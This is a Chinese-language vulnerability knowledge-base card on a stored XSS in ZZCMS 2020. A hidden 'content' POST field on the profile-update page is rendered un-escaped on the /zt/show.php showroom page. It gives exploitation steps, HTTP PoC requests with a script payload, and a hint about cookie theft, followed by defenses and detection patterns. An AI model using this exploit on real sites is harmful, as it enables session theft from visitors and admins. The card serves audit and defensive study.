---
id: web-generic-xss-zzcms-zt-show-user-content-stripfxg-stored
title: ZZCMS 前台用户资料 content 字段可越表单直写：stripfxg 反转义后在 /zt/show.php 展厅页输出存储型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: zzcms-user-content-hidden-field-stripfxg-stored-xss
tags:
- php
- xss
- stored-xss
- zzcms
- mass-assignment
- filter-bypass
- source-audit
cve: []
severity: medium
confidence: high
affected_versions: ZZCMS 2020（原文标注最后更新 2020-07-26）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V887
  verified_at: '2026-11-17T03:27:17+08:00'
  notes: 已对照原文与图33-45核对：图34 top.php 第49行 $content=$row['content']；图35 fetch_array 查询；图38 manage.php 第100行 update 语句含 content='$content'；图41/42 正常修改包无 content、手工追加 content=test123 后图43 数据库生效；图44 content=<script>alert(1)</script>；图31 show.php 第256行 stripfxg($content,true)；图32 第374行 str_replace('{#gsjj}') 与第385行 echo $strout；图45 /zt/show.php?id=1 弹窗。affects 原文明确 ZZCMS 2020，已设置。与 siteconfig 卡入口/权限/sink 不同，非同链。未验证点：展厅页对其他访客的公开可达性按 CMS 展厅功能推断（原文以 id=1 直接访问验证）。
url: /docs/web/generic/xss/web-generic-xss-zzcms-zt-show-user-content-stripfxg-stored/
draft: false
kb_aliases:
- zzcms 前台存储型 XSS
- zt/show.php XSS
- user/manage.php content 注入
- 用户资料隐藏字段直写
- gsjj 模板变量 XSS
---

## 一句话结论

ZZCMS 的 `/user/manage.php?action=modify` 在更新用户资料时无条件读取 `$_POST['content']` 写进 `zzcms_user.content`（表单里根本没有该字段，可手工添加），而 `/zt/show.php` 读取该字段后经 `stripfxg()` 还原转义、替换进模板 `{#gsjj}` 变量并 `echo $strout`，任何注册用户都能把自己的 content 写成 `<script>` 并在任何人访问其展厅页 `/zt/show.php?id=<uid>` 时执行，形成前台存储型 XSS。

## 原理

- 直写点：`/user/manage.php` 顶部 `if ($action=="modify")` 分支里执行 `query("update zzcms_user set ...,content='$content',... where username='...'")`；`$content` 直接取自 `$_POST['content']`，而正常修改资料表单没有 content 输入框——服务端没有校验字段白名单，攻击者往 POST 里追加 `content` 参数即可写入任意内容（mass assignment/隐藏参数）。
- 读取点：`/zt/show.php` 第 256 行 `$gsjj=$gsjj.stripfxg($content,true);`，`$content` 来自 `/zt/top.php` 第 49 行对 `$row["content"]` 的赋值，`$row` 由 `fetch_array()` 从 `zzcms_user` 表按 id 查询得到。
- 输出点：`show.php` 第 374 行 `$strout=str_replace("{#gsjj}",$gsjj,$strout);`，第 385 行 `echo $strout`；模板中 `{#gsjj}` 位置被替换为用户 content，最终原样输出到 HTML。
- 转义被反转：`zc_check()` 先前对 `$_POST` 做了 `htmlspecialchars()+addslashes()`，但 `stripfxg($content,true)` 执行 `stripslashes()` + `htmlspecialchars_decode()`，把 `<script>` 的实体还原，导致存储型 XSS 成立。
- 与后台 sitecount 存储 XSS 的差异：本卡入口是任意注册用户可调用的前台资料修改接口，受害者是访问展厅页的任何用户（包括管理员），无需后台权限；sink 在 `/zt/show.php` 的模板替换。

## 触发条件

- 目标为 ZZCMS 2020（原文审计版本）。
- 开放前台注册，用户可访问 `/user/manage.php` 修改资料。
- `action=modify` 分支无条件把 POST 里的 `content` 拼进 UPDATE 语句（表单无此字段也照样接收）。
- `/zt/show.php` 从 `zzcms_user.content` 取值、经 `stripfxg(...,true)` 反转义后输出。

## 利用步骤

1. 注册并登录普通账号，打开 `/user/manage.php`，点击「修改」并抓包。
2. 正常表单字段（somane、sex、email、qq、oldqq、mobile、Submit 等）保持不变，在 POST body 末尾追加 `content=<script>alert(1)</script>`。
3. 放包后 UPDATE 成功；可在数据库 `zzcms_user.content` 中确认写入 `<script>alert(1)</script>`（原文截图确认）。
4. 访问 `/zt/show.php?id=<该用户 id>`（原文测试用户 id=1），页面弹窗，证明存储型 XSS 可对任何访客触发。
5. 将 alert 替换为窃取 Cookie/以访客身份操作的脚本，诱导管理员或高权限用户访问展厅页。

## PoC

```http
POST /user/manage.php?action=modify HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<普通用户会话>

somane=<任意>&sex=1&email=test%40123.com&qq=123121231&oldqq=123121231&mobile=13212345612&content=<script>alert(1)</script>&Submit=%E6%8F%90%E4%BA%A4
```

```http
GET /zt/show.php?id=1 HTTP/1.1
Host: target
# 页面输出 content 中经 stripfxg 还原的 <script>alert(1)</script>，浏览器弹窗
```

## 变体与关联

- 变体：`content` 对应用户展厅页「公司简介」区块，其他用户可控且经 `stripfxg` 输出的字段（供应信息、联系方式等）也可能存在同类 XSS。
- 变体：若 `content` 只允许管理员编辑，仍可通过越权/会话劫持写入后打前台访客。
- 关联：[[web-generic-xss-zzcms-siteconfig-sitecount-stripfxg-config-stored]]——同 CMS 同根因（stripfxg 反转 zc_check）的后台存储型 XSS，入口/sink 不同。
- 关联：[[web-generic-xss-yxcms-html-in-html-out-decode-stored-xss]]——「输入编码、输出解码」使存储型 XSS 成立的同模式案例。
- 限制：若 `/user/manage.php` 对 POST 字段做白名单校验（忽略未知字段），或 `stripfxg` 不再解码实体，本链失效。

## 检测与防御

- 防御：更新语句只取表单声明的字段（白名单），不要用 `$_POST` 全量拼接；`content` 等字段做 HTML 白名单过滤。
- 防御：移除 `stripfxg()` 的反转义行为；输出时按 HTML 上下文统一编码。
- 防御：用户展厅页与后台管理页做输出编码与 CSP，Cookie 设 HttpOnly。
- 检测：`/user/manage.php?action=modify` 请求中出现表单之外的 `content` 参数且值含 `<script`/`onerror`；`zzcms_user.content` 入库出现 HTML 标签；访问 `/zt/show.php` 的响应含可执行脚本。
